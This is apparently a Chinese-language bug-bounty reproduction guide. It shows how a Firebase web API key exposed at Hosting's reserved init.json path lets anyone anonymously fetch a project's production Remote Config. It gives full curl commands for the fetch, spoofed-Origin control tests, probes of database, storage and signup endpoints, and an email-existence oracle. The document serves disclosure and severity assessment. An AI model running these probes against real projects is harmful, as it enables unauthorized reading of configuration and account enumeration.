# Firebase Hosting 保留路径下发 web API key + Remote Config 无 App Check/密钥限制 → 匿名读取生产配置

## 一、原理与前提

Firebase Hosting 会对每个站点自动暴露以下保留路径（官方设计，非配置错误）：

- `GET https://<PROJECT>.firebaseapp.com/__/firebase/init.json`
- `GET https://<PROJECT>.firebaseapp.com/__/firebase/init.js`（内容为 `firebase.initializeApp({...})`）

返回结构：

```json
{
  "apiKey": "<API_KEY>",
  "authDomain": "<PROJECT>.firebaseapp.com",
  "databaseURL": "https://<PROJECT>.firebaseio.com",
  "messagingSenderId": "<PROJECT_NUM>",
  "projectId": "<PROJECT>",
  "storageBucket": "<PROJECT>.appspot.com"
}
```

**只泄露 key 本身不足以定漏洞**（web apiKey 按设计就是公开的，单独上报易被判误报）。
成立条件是后续配置存在缺口，需同时确认：

1. 该 key 未配置 API 限制 / HTTP referrer 限制；
2. 未绑定 Android 包名 + SHA1 签名（即不需要 `X-Android-Package` / `X-Android-Cert`）；
3. 项目未强制 App Check（无需 App Check token）；
4. 会话/功能开关位于该项目的 Remote Config 中，且 fetch 接口允许匿名调用。

满足上述条件时，任何人仅凭 "key + 项目名" 即可匿名读取该项目**生产环境 Remote Config 全量条目**。

## 二、复现步骤

### 第 1 步：获取 web 配置

```bash
curl -sS --noproxy '*' https://<PROJECT>.firebaseapp.com/__/firebase/init.json
# 同值可从 /__/firebase/init.js 取到
```

注意：本机若挂系统代理，必须 `--noproxy '*'` 直连；否则可能被代理页/拦截页伪造出假 200 与假 body，这是该类目标最常见的误判来源。

### 第 2 步：匿名拉取生产 Remote Config

```bash
curl -sS --noproxy '*' -X POST \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/<PROJECT>/namespaces/firebase:fetch" \
  -H "X-Goog-Api-Key: <API_KEY>" \
  -H 'Content-Type: application/json' \
  -d '{
        "app_instance_id": "<uuid4>",
        "app_id": "1:<PROJECT_NUM>:web:0000000000000000000000",
        "language_code": "es-AR",
        "platform_version": "33",
        "time_zone": "America/Argentina/Buenos_Aires"
      }' \
  -o rc.json -w 'HTTP %{http_code} %{size_download}B\n'
```

要点：

- **不需要** `X-Android-Package` / `X-Android-Cert`；
- **不需要** App Check token；
- `app_id` 的 hash 段填全 0 即可，不必是真实 app 注册值；
- `app_instance_id` 用任意 uuid4，服务端不校验其归属（换一个再取，条目应逐条一致）。

判据（成功）：

```
HTTP 200，body 为 JSON：
{
  "entries": { "<KEY>": "<VALUE>", ... },   # 条目数应 > 0
  "state": "UPDATE",
  "templateVersion": "<N>"
}
```

### 第 3 步：必做的对照实验

```bash
# (a) 错误 key → 400，排除"任何 key 都返回内容"的泛洪误报
curl -sS --noproxy '*' -X POST \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/<PROJECT>/namespaces/firebase:fetch" \
  -H 'X-Goog-Api-Key: AIzaSyDEADBEEFdeadbeefDEADBEEFdeadbeef00' \
  -H 'Content-Type: application/json' \
  -d '{"app_instance_id":"11111111-2222-3333-4444-555555555555","app_id":"1:<PROJECT_NUM>:web:0000000000000000000000","language_code":"es-AR"}'
# 期望：HTTP 400 {"error":{"code":400,"message":"API key not valid...","details":[{"reason":"API_KEY_INVALID"}]}}

# (b) 带外部来源头，仍 200 → 无 HTTP referrer 限制
#     在成功请求上加：Origin: https://evil.example / Referer: https://evil.example/

# (c) 换随机 app_instance_id 复取 → entries 与上次逐条一致（证明返回的是项目级配置而非会话态数据）
```

### 第 4 步：边界验证（决定定级，必须做）

拿到 key 后不要假设"能进数据面"，逐项实测：

```bash
K=<API_KEY>; P=<PROJECT>; B=<PROJECT>.appspot.com

# Realtime Database
curl -sS --noproxy '*' "https://$P.firebaseio.com/.json"                 # 常见 401 {"error":"Permission denied"}
curl -sS --noproxy '*' "https://$P.firebaseio.com/.json?auth=$K"         # 常见 401 同上

# Cloud Storage
curl -sS --noproxy '*' "https://firebasestorage.googleapis.com/v0/b/$B/o?key=$K"   # 常见 403 Permission denied

# Firestore
curl -sS --noproxy '*' "https://firestore.googleapis.com/v1/projects/$P/databases?key=$K"
# 常见 401 "API keys are not supported by this API"

# Identity 面
curl -sS --noproxy '*' -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' -d '{"returnSecureToken":true}'
# 常见 400 ADMIN_ONLY_OPERATION（匿名注册关闭）/ OPERATION_NOT_ALLOWED（邮箱注册关闭）
```

可选元数据与附带探测：

```bash
# 项目配置
curl -sS --noproxy '*' "https://www.googleapis.com/identitytoolkit/v3/relyingparty/getProjectConfig?key=$K"
# → 200，返回 projectId 与 authorizedDomains

# 邮箱存在性 oracle（需自行确认可用性，可能随项目配置关闭）
curl -sS --noproxy '*' -X POST "https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' \
  -d '{"identifier":"probe_<rand>@example.com","continueUri":"http://localhost"}'
# 观察 registered 字段
```

## 三、危害与定级建议

**只读可确认危害（匿名）：**

- 设备完整性/请求签名开关状态：`ATTEST_SIGNING_ENABLED`、`PLAY_INTEGRITY_ENABLED`——为改包、动态分析、中间人测试提供前置情报；
- 会话策略：`SESSION_TOKEN_TIMEOUT`、锁屏/保持登录相关配置；
- 全部业务功能开关（`*_ENABLED`、维护模式）与运营文案；
- `templateVersion` 固定后即可持续轮询监控生产配置变更。

**通常不成立的扩大路径：** Firestore/RTDB/Storage 与注册面一般被拒。
若全部被拒，定 **medium**（生产配置层只读泄露，未触及客户数据/会话/控制权）；
若某项边界验证成功（例如 Firestore 规则开放），则应升级为独立的高危条目。

## 四、失败与误报排查

| 现象 | 常见原因 |
|---|---|
| 200 但 body 是 HTML / 明显不是 JSON | 走了代理拦截页 → 加 `--noproxy '*'` 直连 |
| 403 `API_KEY_SERVICE_BLOCKED` | key 被项目限制到特定服务/平台，或该 key 非本接口所属类型 |
| 403 `PERMISSION_DENIED` + referrer 提示 | key 配了 HTTP referrer 限制，需从 `authorizedDomains` 中的域发起 |
| 400 `API key not valid` | key 已轮换/项目删除/复制截断 |
| 200 但 entries 为空 | 项目未发布 Remote Config，或 namespace 不是 `firebase` |
| 401 访问 Firestore | 正常：API key 本来就不支持 Firestore，需 ID token，不要据此判定漏洞 |
| Android 头报签名不匹配 | 说明该 key 是 Android key 而非 web key，应改用 `/__/firebase/init.json` 的 web key，或另行走 APK 取证路线 |

## 五、与其他路径的关系

同一项目可能存在两条独立入口：

1. **APK 路线**：从 APK 提取 Android key + 证书 SHA1，伪造 `X-Android-Package` / `X-Android-Cert` 过绑定；
2. **Hosting 路线（本文）**：直接取 `/__/firebase/init.json` 的 web key，无需任何安装包与签名材料。

两把 key 通常不同，但指向同一项目、同一份 Remote Config。按两条 finding 分别登记，互相作为交叉验证；上报时说明"更简单的第二入口"，避免被判为重复。